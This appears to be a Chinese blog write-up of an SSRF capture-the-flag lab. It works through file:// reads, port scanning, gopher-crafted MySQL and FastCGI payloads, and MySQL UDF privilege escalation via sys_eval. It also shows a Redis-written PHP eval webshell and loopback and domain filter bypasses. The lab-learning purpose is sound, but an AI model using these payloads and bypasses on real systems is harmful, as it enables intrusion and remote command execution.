---
title: SSRF 靶场（阶段二）
categories:
  - 2026极客
  - Web
tags:
  - SSRF
  - gopher
  - 靶场
description: web 靶场
abbrlink: 32c8b60c
date: 2027-01-02 17:45:00
---

<!-- more -->

- 靶场：Hello-CTF 的 SSRF 练习，阶段二共 10 关

## 1. file 协议与端口扫描

### file 协议读 flag

- 考察 `file` 协议的用法
- 输入 `file:///flag` 发送请求，回显 flag

![file 协议读 flag](01-file-flag.png)

`helloctf{you_got_the_flag}`

### 端口扫描拼 flag

- 先试了常用端口 80、8080、3306、6379，没有结果
- 直接用 Intruder 扫 1–10000 全部端口，在结果里找长度异常的
- `80` 返回长度 493，`3309 / 6380 / 8082 / 9001` 为 206，`23 / 81` 为 205，`0 / 1` 为 182

![Intruder 端口扫描结果](02-port-scan.png)

- 逐个去试，发现几个端口的回显像是 flag 的一部分
- 把回显拼起来，再排列组合，拿到自制 flag

`ctf{y0u_got_the_flag}`

## 2. gopher 构造 POST

### 练习 POST 提交

- 第三关没有 flag，关卡名 `Gopher's mirror`，说明里讲是一个镜像，用来熟悉 gopher 伪协议的用法
- 先写出原始 POST 请求：

```http
POST /ssrf.php HTTP/1.1
Host: 127.0.0.1:18083
Content-Length: 7
Content-Type: application/x-www-form-urlencoded

name=qj
```

![原始 POST 请求](03-post-request.png)

- 在 Burp 里对报文做 URL 编码，套进 `gopher://127.0.0.1:18083/_` 发送

![在 Burp 中对报文字符编码](04-burp-url-encode.png)

![两次编码后发送](05-double-encode-send.png)

### 去掉压缩请求头

- 第四关还是第三关的 POST 提交，任务要求多了：移除 `Accept-Encoding: gzip, deflate`
- 该请求头告诉服务器浏览器支持解压；服务器若启用压缩，返回的网页信息会被压缩成二进制，flag 变成乱码
- 把请求头删掉后重新发送

![未移除 Accept-Encoding 时的响应](06-gzip-response.png)

## 3. MySQL 抓包与 UDF

### MySQL 抓包重放

- 第五关是 MySQL 未授权查询
- 按题目要求用 `sudo -i` 登录，输入密码时终端没有任何回显，属于 Linux 安全设置
- 开两个窗口，分别监听与通信

![sudo 后启动 tcpdump 抓包](07-tcpdump-listen.png)

![mysql 直连时报 Access denied](08-mysql-access-denied.png)

- 另一窗口用 `mysql -h127.0.0.1 -uroot -p` 连接，期间出现一次 `ERROR 1045 Access denied`，重输密码后连通
- 把记录下来的 pcapng 下载到本地，Wireshark 打开，按 TCP 分流过滤
- 蓝色是服务器返回给我们的，红色是我们发送给服务器的
- 目的是记录请求格式用于攻击，选“发送为任意端口、接收为 3306 端口”的数据，显示格式改为原始数据

![Wireshark 按 TCP 流过滤](09-wireshark-tcp-stream.png)

- 去掉换行符：gopher 是 URL，HTTP 解析器会把换行符当请求结束标志，截断后面的数据
- 再做 URL 编码，转换为合法安全字符：在十六进制原数据每两个字符之间加 `%`，用脚本按步长 2 切片完成

![按步长 2 切片加 % 的 Python 脚本](10-url-encode-script.png)

- 把输出里的 IP 改成要攻击的 IP，发送
- 剩下的查库查表与 SQL 注入中获取表名等信息的语句一样

### UDF 写入与查询兜底

- 第六关考 MySQL 未授权文件写入与 UDF 提权：不止拿数据，还要拿到控制权限
- 环境一开始似乎有问题，自己排查不出来，用 agent 修复了环境
- 先用 Gopherus 构造查询插件默认存放路径：`gopherus3 --exploit mysql`，输入查询与用户名 `root`

![gopherus3 生成 MySQL payload](11-gopherus-mysql.png)

- 发送后回显 MySQL 版本 `5.6.51`，最后一行是 `plugin_dir=/usr/lib/mysql/plugin/`，即写入路径

![回显插件目录](12-mysql-plugin-dir.png)

- 从 GitHub 下载一份 `.so`（动态链接库），用 Python 脚本转成十六进制，防止 SQL 把二进制当文本解析出错
- 拼进 Gopherus：`SELECT 0x... INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';`，`INTO DUMPFILE` 就是写入文件
- 发送到靶机，请求结果 `Response bytes: 100`，`Response hex:` 是写入响应

![写入 udf.so 的响应](13-mysql-response-hex.png)

- 创建自定义函数：`CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so';`
  - 加载 `udf.so`，从里面取出 `sys_eval` 函数，返回值是字符串
  - `sys_eval` 内部调用系统 `system()` / `popen()`，执行命令并返回结果
- 再用 Gopherus 生成 `select sys_eval('ls -la /');` 查根目录下 flag 的名字

![gopherus3 生成 sys_eval 查询](14-gopherus-sys-eval.png)

- 尝试两个小时后仍因环境问题无法成功，UDF 提权只能放弃，只学到了流程
- 再试：UDF 跑不通，但能通过查询拿 flag，于是查库查表一路查下去
  - `SHOW DATABASES;`
  - `SHOW TABLES FROM flag;`
  - `SELECT * FROM flag.test;`

![查询数据库列表](15-mysql-show-databases.png)

![查询结果中的 flag](16-mysql-flag.png)

![flag 库中的表](17-mysql-show-tables.png)

`helloctf{you_got_flag}`

## 4. Redis 与 FastCGI

### Redis 写入失败

- 第七关只要往里写 gopher 伪协议或者写一句话木马，靶场就会崩溃
- 原始形式、十六进制、URL 编码全都试过，都不行，只能做到这一步
- 访问 `localhost:18087/shell.php`，看到的是 Redis 写入的 RDB 内容被当作文本读出：`REDIS0009...` 后面跟着 `<?php @eval($_POST[1]);?>`，没有被当成 PHP 执行

![写入的 webshell 被当作文本读取](18-redis-rdb-text.png)

### FastCGI 执行

- 第八关 `evalFastcgi`：已启用 php-fpm，仅监听 `127.0.0.1:9000`，查看 phpinfo 获取更多信息
- 用 Gopherus 生成 FastCGI 协议的 payload，发送后回显 PHP 版本 `7.2.34` 和 flag

![FastCGI 执行回显 flag](19-fastcgi-eval-flag.png)

`helloctf{you_got_first_flag}`

## 5. 环回地址与域名绕过

### 省略段绕过（hostbypass）

- 页面 `Level b1 | hostbypass`：`0 | 0.0.0.0 | 127.1 | 0x7f.0.0.1 | 0177.0.0.1`
- 本关过滤 `127.0.0.1` 和 `localhost`，Python 监听 8181 端口，需要用 GET 发送 `key=helloctf` 参数
- 按前面整理的省略写法，用 `http://127.1:8181/?key=helloctf` 拿到 flag

![127.1 绕过](20-1271-bypass.png)

`helloctf{you_got_the_flag}`

### 域名解析绕过（whyNotDomain?）

- 源码：

```php
$x = parse_url($url);
if (!preg_match('/localhost|\d/i', $x['host'])) {
```

![源码里的 host 正则](21-source-preg-match.png)

- 对 `localhost` 与 0–9 所有数字进行匹配，不区分大小写，命中就返回
- 不用 IP，改用域名解析绕过：提示里给出一个指向 `127.0.0.1` 的域名 `local.hello-ctf.com`
- 只过滤 host 没管端口，用指向 `127.0.0.1` 的纯字母域名加端口号发请求：`http://local.hello-ctf.com:8181/?key=helloctf`
- 做的时候梯子没撤，一直不出 flag；关掉代理后就有了——代理把域名带到外网解析，解析不出 `127.0.0.1`

![用指向 127.0.0.1 的域名绕过](22-domain-bypass.png)

`helloctf{you_got_the_flag}`
